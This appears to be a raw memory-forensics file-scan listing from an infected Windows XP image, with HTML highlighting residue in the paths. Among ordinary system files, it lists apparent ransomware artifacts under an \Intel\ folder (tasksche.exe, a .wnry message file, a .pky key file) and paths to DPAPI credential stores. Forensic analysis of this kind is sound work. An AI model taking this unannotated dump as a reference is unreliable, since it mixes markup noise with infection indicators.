0x22ac4e8	\Documents and Settings\All Users\<span class="token function">Start</span> Menu\Programs\Python 2<span class="token punctuation">.</span>7\Uninstall Python<span class="token punctuation">.</span>lnk	112
0x22ac6e0	\Documents and Settings\All Users\Documents\desktop<span class="token punctuation">.</span>ini	112
0x22ac8d8	\WINDOWS\system32\netcfgx<span class="token punctuation">.</span>dll	112
0x22acb00	\<span class="token variable">$Directory</span>	112
0x22acc68	\WINDOWS\system32\alg<span class="token punctuation">.</span>exe	112
0x22aceb8	\WINDOWS\system32\verclsid<span class="token punctuation">.</span>exe	112
0x22ad258	\<span class="token variable">$Directory</span>	112
0x22ad2f0	\WINDOWS\system32\calc<span class="token punctuation">.</span>exe	112
0x22ad620	\<span class="token variable">$Directory</span>	112
0x22ad6b8	\WINDOWS\system32\ntbackup<span class="token punctuation">.</span>exe	112
0x22ad9e8	\<span class="token variable">$Directory</span>	112
0x22ada80	\WINDOWS\system32\sndrec32<span class="token punctuation">.</span>exe	112
0x22adc78	\Documents and Settings\donny\Recent\Desktop<span class="token punctuation">.</span>ini	112
0x22ae028	\Documents and Settings\All Users\<span class="token function">Start</span> Menu\Programs\Administrative Tools\Performance<span class="token punctuation">.</span>lnk	112
0x22ae218	\<span class="token variable">$Directory</span>	112
0x22ae2b0	\WINDOWS\system32\shimgvw<span class="token punctuation">.</span>dll	112
0x22ae5e0	\<span class="token variable">$Directory</span>	112
0x22aea68	\Program Files\Outlook Express\wab<span class="token punctuation">.</span>exe	112
0x22aed98	\<span class="token variable">$Directory</span>	112
0x22aee30	\WINDOWS\WinSxS\x86_Microsoft<span class="token punctuation">.</span>Windows<span class="token punctuation">.</span>GdiPlus_6595b64144ccf1df_1<span class="token punctuation">.</span>0<span class="token punctuation">.</span>6002<span class="token punctuation">.</span>23084_x-ww_f3f35550	112
0x22af208	\Documents and Settings\donny\My Documents\My Music\Desktop<span class="token punctuation">.</span>ini	112
0x22af400	\WINDOWS\system32\compatUI<span class="token punctuation">.</span>dll	112
0x22af5f8	\WINDOWS\system32\ntshrui<span class="token punctuation">.</span>dll	112
0x22af978	\<span class="token variable">$Directory</span>	112
0x22afa10	\WINDOWS\system32\utilman<span class="token punctuation">.</span>exe	112
0x22afbe0	\WINDOWS\system32\taskkill<span class="token punctuation">.</span>exe	112
0x22afdd8	\Documents and Settings\All Users\<span class="token function">Start</span> Menu\Programs\Windows Movie Maker<span class="token punctuation">.</span>lnk	112
0x22aff90	\Documents and Settings\donny\<span class="token function">Start</span> Menu\Programs\Internet Explorer<span class="token punctuation">.</span>lnk	112
0x22b02b0	\WINDOWS\system32\resutils<span class="token punctuation">.</span>dll	112
0x22b04d8	\WINDOWS\system32\clusapi<span class="token punctuation">.</span>dll	112
0x22b0700	\WINDOWS\system32\wsock32<span class="token punctuation">.</span>dll	112
0x22b0920	\WINDOWS\system32\mtxclu<span class="token punctuation">.</span>dll	112
0x22b0b50	\WINDOWS\system32\colbact<span class="token punctuation">.</span>dll	112
0x22b0d78	\WINDOWS\system32\comsvcs<span class="token punctuation">.</span>dll	112
0x22b1148	\<span class="token variable">$Directory</span>	112
0x22b11e0	\WINDOWS\system32\ntlsapi<span class="token punctuation">.</span>dll	112
0x22b1520	\WINDOWS\system32\lz32<span class="token punctuation">.</span>dll	112
0x22b15b8	\WINDOWS\system32\wbem\wbemcons<span class="token punctuation">.</span>dll	112
0x22b17b8	\WINDOWS\system32\msutb<span class="token punctuation">.</span>dll	112
0x22b1af8	\WINDOWS\system32\actxprxy<span class="token punctuation">.</span>dll	112
0x22b1cc8	\WINDOWS\system32\mstlsapi<span class="token punctuation">.</span>dll	112
0x22b1e98	\WINDOWS\system32\icaapi<span class="token punctuation">.</span>dll	112
0x22b2028	\WINDOWS\system32\wuauclt<span class="token punctuation">.</span>exe	112
0x22b20e8	\WINDOWS\system32\termsrv<span class="token punctuation">.</span>dll	112
0x22b2448	\WINDOWS\system32\wbem\ncprov<span class="token punctuation">.</span>dll	112
0x22b2698	\WINDOWS\system32\wuapi<span class="token punctuation">.</span>dll	112
0x22b2a18	\WINDOWS\system32\browser<span class="token punctuation">.</span>dll	112
0x22b2c80	\WINDOWS\system32\dssenh<span class="token punctuation">.</span>dll	112
0x22b3508	\WINDOWS\system32\wups2<span class="token punctuation">.</span>dll	112
0x22b3750	\WINDOWS\system32\wups<span class="token punctuation">.</span>dll	112
0x22b3b78	\WINDOWS\system32\wbem\wbemess<span class="token punctuation">.</span>dll	112
0x22b3d00	\WINDOWS\system32\mui\040D	112
0x22b3dc0	\WINDOWS\system32\mui\040C	112
0x22b3f28	\WINDOWS\system32\wbem\wmiprvsd<span class="token punctuation">.</span>dll	112
0x22b4810	\WINDOWS\system32\fldrclnr<span class="token punctuation">.</span>dll	112
0x22b5028	\WINDOWS\system32\cabinet<span class="token punctuation">.</span>dll	112
0x22b52a0	\<span class="token variable">$Directory</span>	112
0x22b5338	\WINDOWS\system32\wbem\Repository\FS\OBJECTS<span class="token punctuation">.</span><span class="token keyword">DATA</span>	112
0x22b5530	\WINDOWS\WinSxS\x86_Microsoft<span class="token punctuation">.</span>Windows<span class="token punctuation">.</span>Common-Controls_6595b64144ccf1df_6<span class="token punctuation">.</span>0<span class="token punctuation">.</span>2600<span class="token punctuation">.</span>6028_x-ww_61e65202	112
0x22b5728	\WINDOWS\system32\wbem\repdrvfs<span class="token punctuation">.</span>dll	112
0x22b5a50	\WINDOWS\system32\wbem\wmiutils<span class="token punctuation">.</span>dll	112
0x22b5c20	\WINDOWS\system32\wbem\wbemsvc<span class="token punctuation">.</span>dll	112
0x22b5e70	\WINDOWS\system32\mspatcha<span class="token punctuation">.</span>dll	112
0x22b6028	\Endpoint	112
0x22b62d8	\WINDOWS\system32\winhttp<span class="token punctuation">.</span>dll	112
0x22b65f0	\WINDOWS\system32\wuaueng<span class="token punctuation">.</span>dll	112
0x22b6e70	\WINDOWS\system32\wuauserv<span class="token punctuation">.</span>dll	112
0x22b7330	\WINDOWS\system32\wbem\fastprox<span class="token punctuation">.</span>dll	112
0x22b77f8	\WINDOWS\system32\wbem\esscli<span class="token punctuation">.</span>dll	112
0x22b7b38	\WINDOWS\system32\wbem\wbemcore<span class="token punctuation">.</span>dll	112
0x22b7f90	\WINDOWS\system32\wbem\wbemcomn<span class="token punctuation">.</span>dll	112
0x22b8028	\WINDOWS\system32\seclogon<span class="token punctuation">.</span>dll	112
0x22b8280	\WINDOWS\system32\wbem\wbemprox<span class="token punctuation">.</span>dll	112
0x22b84a8	\WINDOWS\system32\msi<span class="token punctuation">.</span>dll	112
0x22b8740	\WINDOWS\system32\wscsvc<span class="token punctuation">.</span>dll	112
0x22b8938	\WINDOWS\system32\trkwks<span class="token punctuation">.</span>dll	112
0x22b8b88	\WINDOWS\system32\srsvc<span class="token punctuation">.</span>dll	112
0x22b8e40	\WINDOWS\system32\sens<span class="token punctuation">.</span>dll	112
0x22b9288	\WINDOWS\system32\regsvc<span class="token punctuation">.</span>dll	112
0x22b94b0	\	112
0x22b9960	\WINDOWS\system32\psbase<span class="token punctuation">.</span>dll	112
0x22b9b88	\WINDOWS\system32\pstorsvc<span class="token punctuation">.</span>dll	112
0x22b9db0	\WINDOWS\system32\netmsg<span class="token punctuation">.</span>dll	112
0x22b9f90	\WINDOWS\system32\winipsec<span class="token punctuation">.</span>dll	112
0x22ba1f8	\WINDOWS\system32\oakley<span class="token punctuation">.</span>dll	112
0x22ba450	\WINDOWS\system32\ipsecsvc<span class="token punctuation">.</span>dll	112
0x22ba6a8	\WINDOWS\system32\srvsvc<span class="token punctuation">.</span>dll	112
0x22baa88	\<span class="token variable">$Directory</span>	112
0x22bab20	\WINDOWS\pchealth\helpctr\binaries\pchsvc<span class="token punctuation">.</span>dll	112
0x22bad60	\WINDOWS\system32\ersvc<span class="token punctuation">.</span>dll	112
0x22baf90	\WINDOWS\system32\dmserver<span class="token punctuation">.</span>dll	112
0x22bb1d0	\WINDOWS\system32\certcli<span class="token punctuation">.</span>dll	112
0x22bb400	\WINDOWS\system32\cryptsvc<span class="token punctuation">.</span>dll	112
0x22bb7f8	\Intel\ivecuqmanpnirkt615\00000000<span class="token punctuation">.</span>pky	112
0x22bb9c8	\Documents and Settings\LocalService\Local Settings\History\History<span class="token punctuation">.</span>IE5\index<span class="token punctuation">.</span>dat	112
0x22bbbd8	\Documents and Settings\LocalService\Cookies\index<span class="token punctuation">.</span>dat	112
0x22bbde8	\Documents and Settings\LocalService\Local Settings\Temporary Internet Files\Content<span class="token punctuation">.</span>IE5\index<span class="token punctuation">.</span>dat	112
0x22bbf90	\WINDOWS\system32\webclnt<span class="token punctuation">.</span>dll	112
0x22bc200	\net\NtControlPipe8	112
0x22bc310	\WINDOWS\system32\sfc_os<span class="token punctuation">.</span>dll	112
0x22bc688	\<span class="token variable">$Directory</span>	112
0x22bcc50	\WINDOWS\system32\midimap<span class="token punctuation">.</span>dll	112
0x22bce70	\WINDOWS\system32\msacm32<span class="token punctuation">.</span>drv	112
0x22bd0d0	\WINDOWS\system32\mstsc<span class="token punctuation">.</span>exe	112
0x22bd2c8	\WINDOWS\system32\BrowserChoice<span class="token punctuation">.</span>exe	112
0x22bd3d0	\WINDOWS\system32\odbc32<span class="token punctuation">.</span>dll	112
0x22bd610	\WINDOWS\system32\mspaint<span class="token punctuation">.</span>exe	112
0x22bd868	\Topology	112
0x22bdac8	\WINDOWS\system32\mydocs<span class="token punctuation">.</span>dll	112
0x22bddd0	\<span class="token punctuation">{</span>9B365890-165F-11D0-A195-0020AFD156E4<span class="token punctuation">}</span>	112
0x22bdf90	\WINDOWS\system32\accwiz<span class="token punctuation">.</span>exe	112
0x22be268	\<span class="token punctuation">{</span>9B365890-165F-11D0-A195-0020AFD156E4<span class="token punctuation">}</span>	112
0x22be500	\WINDOWS\system32\wdmaud<span class="token punctuation">.</span>drv	112
0x22be730	\Documents and Settings\donny\Application <span class="token keyword">Data</span>\Microsoft\Protect\CREDHIST	112
0x22bea60	\<span class="token variable">$Directory</span>	112
0x22beaf8	\Documents and Settings\donny\Application <span class="token keyword">Data</span>\Microsoft\Protect\S-1-5-21-602162358-764733703-1957994488-1003\f6ef8b17-2d2e-43f2-ad8d-55572ca41909	112
0x22becf0	\WINDOWS\system32\wkssvc<span class="token punctuation">.</span>dll	112
0x22bee00	\WINDOWS\WinSxS\x86_Microsoft<span class="token punctuation">.</span>Windows<span class="token punctuation">.</span>Common-Controls_6595b64144ccf1df_6<span class="token punctuation">.</span>0<span class="token punctuation">.</span>2600<span class="token punctuation">.</span>6028_x-ww_61e65202\comctl32<span class="token punctuation">.</span>dll	112
0x22bef28	\WINDOWS\system32\audiosrv<span class="token punctuation">.</span>dll	112
0x22bf038	\<span class="token variable">$Directory</span>	112
0x22bf350	\WINDOWS\system32\spoolsv<span class="token punctuation">.</span>exe	112
0x22bf598	\WINDOWS\system32\msidle<span class="token punctuation">.</span>dll	112
0x22bf9a0	\WINDOWS\system32\schedsvc<span class="token punctuation">.</span>dll	112
0x22c0110	\WINDOWS\system32\stdole2<span class="token punctuation">.</span>tlb	112
0x22c02e0	\WINDOWS\system32\vssapi<span class="token punctuation">.</span>dll	112
0x22c05e8	\WINDOWS\system32\wbem\wmisvc<span class="token punctuation">.</span>dll	112
0x22c08d0	\WINDOWS\Fonts\framdit<span class="token punctuation">.</span>ttf	112
0x22c0b00	\WINDOWS\system32\MSIMTF<span class="token punctuation">.</span>dll	112
0x22c0cf8	\WINDOWS\system32\themeui<span class="token punctuation">.</span>dll	112
0x22c1028	\WINDOWS\system32\eappcfg<span class="token punctuation">.</span>dll	112
0x22c10d8	\WINDOWS\system32\desk<span class="token punctuation">.</span>cpl	112
0x22c12a8	\WINDOWS\system32\shdocvw<span class="token punctuation">.</span>dll	112
0x22c16f0	\WINDOWS\system32\browseui<span class="token punctuation">.</span>dll	112
0x22c1808	\<span class="token variable">$Directory</span>	112
0x22c1950	\WINDOWS\Resources\Themes\Luna\luna<span class="token punctuation">.</span>msstyles	112
0x22c1bf0	\WINDOWS\system32\wzcsapi<span class="token punctuation">.</span>dll	112
0x22c1e20	\WINDOWS\system32\eappprxy<span class="token punctuation">.</span>dll	112
0x22c2028	\Documents and Settings\donny\<span class="token function">Start</span> Menu\Programs\Accessories\Accessibility\Narrator<span class="token punctuation">.</span>lnk	112
0x22c22d8	\WINDOWS\system32\onex<span class="token punctuation">.</span>dll	112
0x22c2508	\WINDOWS\system32\dot3dlg<span class="token punctuation">.</span>dll	112
0x22c26d8	\WINDOWS\system32\credui<span class="token punctuation">.</span>dll	112
0x22c2930	\Documents and Settings\All Users\<span class="token function">Start</span> Menu\Programs\Accessories\Communications\New Connection Wizard<span class="token punctuation">.</span>lnk	112
0x22c2d60	\WINDOWS\system32\netman<span class="token punctuation">.</span>dll	112
0x22c3028	\WINDOWS\system32\rasapi32<span class="token punctuation">.</span>dll	112
0x22c34e0	\WINDOWS\system32\raschap<span class="token punctuation">.</span>dll	112
0x22c3740	\WINDOWS\system32\riched20<span class="token punctuation">.</span>dll	112
0x22c3968	\WINDOWS\Fonts\arialbi<span class="token punctuation">.</span>ttf	112
0x22c3bc8	\WINDOWS\system32\tapi32<span class="token punctuation">.</span>dll	112
0x22c3df8	\WINDOWS\system32\rasman<span class="token punctuation">.</span>dll	112
0x22c4240	\WINDOWS\system32\adsldpc<span class="token punctuation">.</span>dll	112
0x22c4480	\WINDOWS\system32\activeds<span class="token punctuation">.</span>dll	112
0x22c46b8	\WINDOWS\system32\mprapi<span class="token punctuation">.</span>dll	112
0x22c48e8	\WINDOWS\system32\cryptui<span class="token punctuation">.</span>dll	112
0x22c4b30	\WINDOWS\system32\rastls<span class="token punctuation">.</span>dll	112
0x22c4d98	\WINDOWS\system32\Microsoft\Protect\S-1-5-18\User\68fa1b6e-57a3-4316-98e3-8fa780aa107b	112
0x22c4f90	\WINDOWS\Fonts\arial<span class="token punctuation">.</span>ttf	112
0x22c5290	\WINDOWS\system32\userinit<span class="token punctuation">.</span>exe	112
0x22c54d0	\WINDOWS\system32\secupd<span class="token punctuation">.</span>dat	112
0x22c56d0	\WINDOWS\system32\secupd<span class="token punctuation">.</span>sig	112
0x22c58d0	\WINDOWS\system32\oembios<span class="token punctuation">.</span>dat	112
0x22c5ad0	\WINDOWS\system32\oembios<span class="token punctuation">.</span>sig	112
0x22c5cd0	\WINDOWS\system32\dpcdll<span class="token punctuation">.</span>dll	112
0x22c5f90	\WINDOWS\system32\powrprof<span class="token punctuation">.</span>dll	112
0x22c6c80	\WINDOWS\system32\cscui<span class="token punctuation">.</span>dll	112
0x22c6f90	\<span class="token variable">$Directory</span>	112
0x22c70e0	\WINDOWS\Web\Wallpaper\Bliss<span class="token punctuation">.</span>bmp	112
0x22c72b0	\Intel\ivecuqmanpnirkt615\msg\m_english<span class="token punctuation">.</span>wnry	112
0x22c74a8	\Documents and Settings\donny\Local Settings\desktop<span class="token punctuation">.</span>ini	112
0x22c75b8	\WINDOWS\system32\shsvcs<span class="token punctuation">.</span>dll	112
0x22c7720	\Documents and Settings\All Users\<span class="token function">Start</span> Menu\Windows Catalog<span class="token punctuation">.</span>lnk	112
0x22c7e18	\WINDOWS\system32\shgina<span class="token punctuation">.</span>dll	112
0x22c8190	\<span class="token variable">$Directory</span>	112
0x22c8228	\WINDOWS\WinSxS\x86_Microsoft<span class="token punctuation">.</span>Windows<span class="token punctuation">.</span>Common-Controls_6595b64144ccf1df_6<span class="token punctuation">.</span>0<span class="token punctuation">.</span>2600<span class="token punctuation">.</span>6028_x-ww_61e65202	112
0x22c8448	\Documents and Settings\All Users\<span class="token function">Start</span> Menu\Programs\Administrative Tools\<span class="token keyword">Data</span> Sources <span class="token punctuation">(</span>ODBC<span class="token punctuation">)</span><span class="token punctuation">.</span>lnk	112
0x22c8668	\WINDOWS\system32\clbcatq<span class="token punctuation">.</span>dll	112
0x22c8960	\WINDOWS\system32\esent<span class="token punctuation">.</span>dll	112
0x22c8ab8	\Documents and Settings\donny\NTUSER<span class="token punctuation">.</span>DAT<span class="token punctuation">.</span>LOG	112
0x22c8e58	\WINDOWS\system32\dot3api<span class="token punctuation">.</span>dll	112
0x22c90b8	\WINDOWS\system32\qutil<span class="token punctuation">.</span>dll	112
0x22c9318	\WINDOWS\system32\atl<span class="token punctuation">.</span>dll	112
0x22c9558	\WINDOWS\system32\eapolqec<span class="token punctuation">.</span>dll	112
0x22c9728	\WINDOWS\system32\wmi<span class="token punctuation">.</span>dll	112
0x22c9930	\WINDOWS\system32\rtutils<span class="token punctuation">.</span>dll	112
0x22c9b60	\WINDOWS\system32\wzcsvc<span class="token punctuation">.</span>dll	112
0x22c9f28	\WINDOWS\system32\lmhsvc<span class="token punctuation">.</span>dll	112
0x22ca028	\WINDOWS\system32\msimg32<span class="token punctuation">.</span>dll	112
0x22ca188	\WINDOWS\system32\oleaccrc<span class="token punctuation">.</span>dll	112
0x22ca578	\WINDOWS\system32\winspool<span class="token punctuation">.</span>drv	112
0x22ca7c0	\WINDOWS\system32\wlnotify<span class="token punctuation">.</span>dll	112
0x22ca990	\WINDOWS\system32\dimsntfy<span class="token punctuation">.</span>dll	112
0x22cabb8	\WINDOWS\system32\cscdll<span class="token punctuation">.</span>dll	112
0x22cadf0	\WINDOWS\system32\oleacc<span class="token punctuation">.</span>dll	112
0x22cb5d8	\WINDOWS\system32\duser<span class="token punctuation">.</span>dll	112
0x22cb968	\WINDOWS\system32\ntkrnlpa<span class="token punctuation">.</span>exe	112
0x22cbb68	\WINDOWS\Fonts\micross<span class="token punctuation">.</span>ttf	112
0x22cbe00	\WINDOWS\system32\logonui<span class="token punctuation">.</span>exe<span class="token punctuation">.</span>manifest	112
0x22cbf90	\WINDOWS\system32\logonui<span class="token punctuation">.</span>exe	112
0x22ccad8	\WINDOWS\system32\shimgvw<span class="token punctuation">.</span>dll	112
0x22cd120	\Documents and Settings\donny\Local Settings\Application <span class="token keyword">Data</span>\Microsoft\Windows\UsrClass<span class="token punctuation">.</span>dat	112
0x22cf208	\WINDOWS\system32\dnsrslvr<span class="token punctuation">.</span>dll	112
0x22cf3d8	\net\NtControlPipe6	112
0x22cf5d0	\WINDOWS\system32\mui\0009	112
0x22cf6e0	\WINDOWS\system32\odbcint<span class="token punctuation">.</span>dll	112
0x22cf848	\Documents and Settings\donny\Local Settings\Application <span class="token keyword">Data</span>\Microsoft\Windows\UsrClass<span class="token punctuation">.</span>dat<span class="token punctuation">.</span>LOG	112
0x22cfbf8	\WINDOWS\system32\dhcpcsvc<span class="token punctuation">.</span>dll	112
0x22cfec0	\WINDOWS\system32	112
0x22d0740	\<span class="token variable">$Directory</span>	112
0x22d07d8	\Program Files\Common Files\System\ado	112
0x22d09d0	\WINDOWS\system32\rasadhlp<span class="token punctuation">.</span>dll	112
0x22d0be0	\WINDOWS\system32\winrnr<span class="token punctuation">.</span>dll	112
0x22d0e00	\WINDOWS\system32\wshtcpip<span class="token punctuation">.</span>dll	112
0x22d1028	\WINDOWS\system32\config\SysEvent<span class="token punctuation">.</span>Evt	112
0x22d10d8	\WINDOWS\system32\hnetcfg<span class="token punctuation">.</span>dll	112
0x22d12a8	\WINDOWS\system32\mswsock<span class="token punctuation">.</span>dll	112
0x22d1478	\WINDOWS\system32\ntoskrnl<span class="token punctuation">.</span>exe	112
0x22d1678	\Program Files\MSN Gaming Zone\Windows	112
0x22d1870	\WINDOWS\inf	112
0x22d1a68	\Program Files\Common Files\System\Ole DB	112
0x22d1ce0	\net\NtControlPipe5	112
0x22d2120	\WINDOWS\system32\ncobjapi<span class="token punctuation">.</span>dll	112
0x22d23a8	\WINDOWS\system32\config\SecEvent<span class="token punctuation">.</span>Evt	112
0x22d25a0	\WINDOWS\system32\config\Internet<span class="token punctuation">.</span>evt	112
0x22d28d0	\<span class="token variable">$Directory</span>	112
0x22d2968	\WINDOWS\system32\config\AppEvent<span class="token punctuation">.</span>Evt	112
0x22d2b78	\WINDOWS\system32\netevent<span class="token punctuation">.</span>dll	112
0x22d2d80	\WINDOWS\system32\eventlog<span class="token punctuation">.</span>dll	112
0x22d2f28	\Intel\ivecuqmanpnirkt615\tasksche<span class="token punctuation">.</span>exe	112
0x22d3198	\WINDOWS\system32\rpcss<span class="token punctuation">.</span>dll	112
0x22d3548	\WINDOWS\system32\ntmarta<span class="token punctuation">.</span>dll	112
0x22d3780	\WINDOWS\system32\svchost<span class="token punctuation">.</span>exe	112
0x22d39a0	\WINDOWS\system32\scecli<span class="token punctuation">.</span>dll	112
0x22d3bd0	\WINDOWS\system32\wtsapi32<span class="token punctuation">.</span>dll	112
0x22d3da0	\WINDOWS\system32\winscard<span class="token punctuation">.</span>dll	112
0x22d3f90	\WINDOWS\system32\tspkg<span class="token punctuation">.</span>dll	112
0x22d4240	\WINDOWS\system32\rsaenh<span class="token punctuation">.</span>dll	112
0x22d4710	\WINDOWS\system32\wdigest<span class="token punctuation">.</span>dll	112
0x22d48e0	\WINDOWS\system32\w32time<span class="token punctuation">.</span>dll	112
0x22d4bd0	\WINDOWS\system32\netlogon<span class="token punctuation">.</span>dll	112
0x22d4e00	\WINDOWS\system32\iphlpapi<span class="token punctuation">.</span>dll	112
0x22d4f90	\WINDOWS\system32\msv1_0<span class="token punctuation">.</span>dll	112
0x22d5598	\WINDOWS\system32\kerberos<span class="token punctuation">.</span>dll	112
0x22d5850	\WINDOWS\system32\msprivs<span class="token punctuation">.</span>dll	112
0x22d5a50	\WINDOWS\system32\WindowsLogon<span class="token punctuation">.</span>manifest	112
0x22d5c48	\WINDOWS\system32\MSCTF<span class="token punctuation">.</span>dll	112
0x22d61b0	\<span class="token variable">$Directory</span>	112
0x22d6440	\WINDOWS\system32\msnsspc<span class="token punctuation">.</span>dll	112
0x22d6610	\WINDOWS\system32\digest<span class="token punctuation">.</span>dll	112
0x22d6878	\WINDOWS\system32\credssp<span class="token punctuation">.</span>dll	112
0x22d6a48	\WINDOWS\system32\schannel<span class="token punctuation">.</span>dll	112
0x22d6c18	\WINDOWS\system32\msvcrt40<span class="token punctuation">.</span>dll	112
0x22d6de8	\WINDOWS\system32\msapsspc<span class="token punctuation">.</span>dll	112
0x22d6f90	\WINDOWS\system32\uxtheme<span class="token punctuation">.</span>dll	112
0x22d71c8	\WINDOWS\system32\msacm32<span class="token punctuation">.</span>dll	112
0x22d7398	\WINDOWS\system32\winmm<span class="token punctuation">.</span>dll	112
0x22d7568	\WINDOWS\AppPatch\AcGenral<span class="token punctuation">.</span>dll	112
0x22d7840	\WINDOWS\system32\cryptdll<span class="token punctuation">.</span>dll	112
0x22d7a78	\WINDOWS\system32\samsrv<span class="token punctuation">.</span>dll	112
0x22d7d58	\WINDOWS\system32\samlib<span class="token punctuation">.</span>dll	112
0x22d7f28	\WINDOWS\system32\dnsapi<span class="token punctuation">.</span>dll	112
0x22d8388	\WINDOWS\system32\ntdsapi<span class="token punctuation">.</span>dll	112
0x22d8558	\WINDOWS\AppPatch\AcAdProc<span class="token punctuation">.</span>dll	112
0x22d8728	\WINDOWS\system32\shimeng<span class="token punctuation">.</span>dll	112
0x22d88f8	\WINDOWS\system32\umpnpmgr<span class="token punctuation">.</span>dll	112
0x22d8ac8	\WINDOWS\system32\scesrv<span class="token punctuation">.</span>dll	112
0x22d8d18	\WINDOWS\system32\msvcp60<span class="token punctuation">.</span>dll	112
0x22d8ec0	\WINDOWS\system32\ncobjapi<span class="token punctuation">.</span>dll	112
0x22d9160	\WINDOWS\system32\lsasrv<span class="token punctuation">.</span>dll	112
0x22d9330	\WINDOWS\system32\lsass<span class="token punctuation">.</span>exe	112
0x22d9748	\WINDOWS\WinSxS\Policies\x86_policy<span class="token punctuation">.</span>5<span class="token punctuation">.</span>1<span class="token punctuation">.</span>Microsoft<span class="token punctuation">.</span>Windows<span class="token punctuation">.</span>SystemCompatible_6595b64144ccf1df_x-ww_a0111510\5<span class="token punctuation">.</span>1<span class="token punctuation">.</span>2600<span class="token punctuation">.</span>2000<span class="token punctuation">.</span>Policy	112
0x22d9940	\WINDOWS\bootstat<span class="token punctuation">.</span>dat	112
0x22d9b38	\WINDOWS\WinSxS\x86_Microsoft<span class="token punctuation">.</span>Windows<span class="token punctuation">.</span>Common-Controls_6595b64144ccf1df_6<span class="token punctuation">.</span>0<span class="token punctuation">.</span>2600<span class="token punctuation">.</span>6028_x-ww_61e65202	112
0x22d9e68	\<span class="token variable">$Directory</span>	112
0x22da2c0	\<span class="token variable">$Directory</span>	112
0x22da688	\<span class="token variable">$Directory</span>	112
0x22da720	\WINDOWS\system32	112
0x22da918	\WINDOWS\system32	112
0x22dab10	\WINDOWS\system32\services<span class="token punctuation">.</span>exe	112
0x22dace0	\WINDOWS\AppPatch\sysmain<span class="token punctuation">.</span>sdb	112
0x22db618	\WINDOWS\system32\sfc_os<span class="token punctuation">.</span>dll	112
0x22db7e8	\WINDOWS\system32\sfc<span class="token punctuation">.</span>dll	112
0x22db9f8	\WINDOWS\system32\shsvcs<span class="token punctuation">.</span>dll	112
0x22dbcf0	\WINDOWS\system32\odbcint<span class="token punctuation">.</span>dll	112
0x22dbf00	\WINDOWS\WindowsShell<span class="token punctuation">.</span>Manifest	112
0x22dc180	\WINDOWS\WinSxS\x86_Microsoft<span class="token punctuation">.</span>Windows<span class="token punctuation">.</span>Common-Controls_6595b64144ccf1df_6<span class="token punctuation">.</span>0<span class="token punctuation">.</span>2600<span class="token punctuation">.</span>6028_x-ww_61e65202\comctl32<span class="token punctuation">.</span>dll	112
0x22dc488	\<span class="token variable">$Directory</span>	112
0x22dc520	\InitShutdown	112
0x22dc850	\<span class="token variable">$Directory</span>	112
0x22dc8e8	\InitShutdown	112
0x22dcae0	\WINDOWS\system32\sxs<span class="token punctuation">.</span>dll	112
0x22dcd50	\<span class="token variable">$Directory</span>	112
0x22dceb8	\WINDOWS\system32\odbc32<span class="token punctuation">.</span>dll	112
0x22dd168	\WINDOWS\system32\msgina<span class="token punctuation">.</span>dll	112
0x22dd3b8	\WINDOWS\system32	112
0x22dd520	\WINDOWS\system32\MSCTFIME<span class="token punctuation">.</span>IME	112
0x22dd6f0	\WINDOWS\Fonts\marlett<span class="token punctuation">.</span>ttf	112
0x22dd8c0	\WINDOWS\Fonts\tahoma<span class="token punctuation">.</span>ttf	112
0x22ddb88	\WINDOWS\Fonts\tahomabd<span class="token punctuation">.</span>ttf	112
0x22ddd58	\WINDOWS\Fonts\trebucbd<span class="token punctuation">.</span>ttf	112
0x22ddf28	\WINDOWS\Fonts\serife<span class="token punctuation">.</span>fon	112
0x22de160	\WINDOWS\Fonts\sserife<span class="token punctuation">.</span>fon	112
0x22de380	\WINDOWS\Fonts\coure<span class="token punctuation">.</span>fon	112
0x22de588	\WINDOWS\Fonts\wst_swed<span class="token punctuation">.</span>fon	112
0x22de788	\WINDOWS\Fonts\wst_span<span class="token punctuation">.</span>fon	112
0x22de988	\WINDOWS\Fonts\wst_ital<span class="token punctuation">.</span>fon	112
0x22deb88	\WINDOWS\Fonts\wst_germ<span class="token punctuation">.</span>fon	112
0x22ded58	\WINDOWS\Fonts\wst_fren<span class="token punctuation">.</span>fon	112
0x22def28	\WINDOWS\Fonts\wst_engl<span class="token punctuation">.</span>fon	112
0x22df0e8	\WINDOWS\Fonts\wst_czec<span class="token punctuation">.</span>fon	112
0x22df2b8	\WINDOWS\Fonts\symbole<span class="token punctuation">.</span>fon	112
0x22df4d8	\WINDOWS\Fonts\smalle<span class="token punctuation">.</span>fon	112
0x22df6a8	\WINDOWS\Fonts\modern<span class="token punctuation">.</span>fon	112
0x22df878	\WINDOWS\Fonts\script<span class="token punctuation">.</span>fon	112
0x22dfa80	\WINDOWS\Fonts\roman<span class="token punctuation">.</span>fon	112
0x22dfc90	\WINDOWS\system32\kbdus<span class="token punctuation">.</span>dll	112
0x22e0038	\<span class="token variable">$Directory</span>	112
0x22e0278	\WINDOWS\system32\sortkey<span class="token punctuation">.</span>nls	112
0x22e0488	\WINDOWS\system32\imm32<span class="token punctuation">.</span>dll	112
0x22e0658	\WINDOWS\system32\ctype<span class="token punctuation">.</span>nls	112
0x22e0828	\WINDOWS\system32\ws2help<span class="token punctuation">.</span>dll	112
0x22e09f8	\WINDOWS\system32\ws2_32<span class="token punctuation">.</span>dll	112
0x22e0c60	\WINDOWS\system32\wintrust<span class="token punctuation">.</span>dll	112
0x22e0e30	\WINDOWS\system32\winsta<span class="token punctuation">.</span>dll	112
0x22e1278	\WINDOWS\system32\setupapi<span class="token punctuation">.</span>dll	112
0x22e1448	\WINDOWS\system32\regapi<span class="token punctuation">.</span>dll	112
0x22e1680	\WINDOWS\system32\psapi<span class="token punctuation">.</span>dll	112
0x22e1850	\WINDOWS\system32\netapi32<span class="token punctuation">.</span>dll	112
0x22e1b60	\WINDOWS\system32\profmap<span class="token punctuation">.</span>dll	112
0x22e1d30	\WINDOWS\system32\nddeapi<span class="token punctuation">.</span>dll	112
0x22e1f00	\WINDOWS\system32\msasn1<span class="token punctuation">.</span>dll	112
0x22e2118	\WINDOWS\system32\crypt32<span class="token punctuation">.</span>dll	112
0x22e22e8	\WINDOWS\system32\authz<span class="token punctuation">.</span>dll	112
0x22e2520	\WINDOWS\system32\winlogon<span class="token punctuation">.</span>exe	112
0x22e2a80	\WINDOWS\Fonts\cga40woa<span class="token punctuation">.</span>fon	112
0x22e2c78	\WINDOWS\Fonts\cga80woa<span class="token punctuation">.</span>fon	112
0x22e2e70	\WINDOWS\Fonts\ega40woa<span class="token punctuation">.</span>fon	112
0x22e39c8	\net\NtControlPipe7	112
0x22e3f90	\WINDOWS\system32\win32k<span class="token punctuation">.</span>sys	112
0x22e4298	\WINDOWS\Fonts\ega80woa<span class="token punctuation">.</span>fon	112
